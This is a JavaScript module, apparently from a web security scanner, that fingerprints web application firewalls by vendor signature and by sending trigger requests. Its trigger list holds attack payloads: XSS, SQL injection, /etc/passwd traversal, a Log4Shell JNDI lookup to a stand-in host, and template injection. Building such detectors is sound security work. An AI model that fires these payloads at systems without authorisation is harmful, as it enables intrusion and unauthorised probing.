const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanWAF(targetUrl) {
    const results = [];
    results._requestLog = [];

    // Benign request baseline
    let baseStatus = 200, baseBody = '';
    try {
        const res = await fetchPage(targetUrl);
        baseStatus = res.status; baseBody = typeof res.data === 'string' ? res.data : '';
    } catch { }

    // Trigger WAF with common attack strings
    const triggers = [
        '<script>alert(1)</script>', "' OR 1=1--", '../../etc/passwd',
        'SELECT * FROM users', '${jndi:ldap://evil.com/x}', '{{7*7}}'
    ];

    let wafDetected = false;
    for (const t of triggers) {
        try {
            const testUrl = `${targetUrl}${targetUrl.includes('?') ? '&' : '?'}test=${encodeURIComponent(t)}`;
            const res = await fetchPage(testUrl, { timeout: 8000 });
            results._requestLog.push(logRequest('GET', testUrl, res.status, res._elapsed, 'waf-trigger'));
            const body = typeof res.data === 'string' ? res.data : '';

            if (res.status === 403 || res.status === 406 || res.status === 429 || res.status === 503) {
                wafDetected = true;
                results.push(makeResult('waf', `WAF blocks: ${t.substring(0, 30)}`, 'info', `HTTP ${res.status} returned — WAF/IPS active.`));
            }

            // WAF fingerprinting from headers/body
            const signatures = [
                [/cloudflare/i, 'Cloudflare'], [/akamai/i, 'Akamai'],
                [/sucuri/i, 'Sucuri'], [/incapsula|imperva/i, 'Imperva/Incapsula'],
                [/barracuda/i, 'Barracuda'], [/f5|big-?ip/i, 'F5 BIG-IP'],
                [/fortiweb|fortigate/i, 'Fortinet'], [/ModSecurity|mod_security/i, 'ModSecurity'],
                [/aws.*waf|awselb/i, 'AWS WAF'], [/azure.*front/i, 'Azure Front Door'],
                [/ddos-guard/i, 'DDoS-Guard'], [/wordfence/i, 'Wordfence'],
                [/comodo/i, 'Comodo'], [/citrix/i, 'Citrix NetScaler'],
                [/stackpath/i, 'StackPath'], [/fastly/i, 'Fastly']
            ];
            const allText = JSON.stringify(res.headers) + body;
            for (const [sig, name] of signatures) {
                if (sig.test(allText)) {
                    results.push(makeResult('waf', `WAF Detected: ${name}`, 'info', `${name} WAF/CDN identified from response signatures.`, { waf: name }));
                    wafDetected = true;
                }
            }
        } catch { }
    }

    // Check for rate limiting headers
    try {
        const res = await fetchPage(targetUrl);
        const h = res.headers;
        if (h['x-ratelimit-limit'] || h['x-rate-limit-limit'] || h['ratelimit-limit']) {
            results.push(makeResult('waf', 'Rate limiting headers present', 'info', JSON.stringify({
                limit: h['x-ratelimit-limit'] || h['ratelimit-limit'],
                remaining: h['x-ratelimit-remaining'] || h['ratelimit-remaining']
            })));
        }
    } catch { }

    if (!wafDetected) results.push(makeResult('waf', 'No WAF detected', 'medium', 'No Web Application Firewall was detected — attacks are not being filtered.'));
    return results;
}
module.exports = { scanWAF };
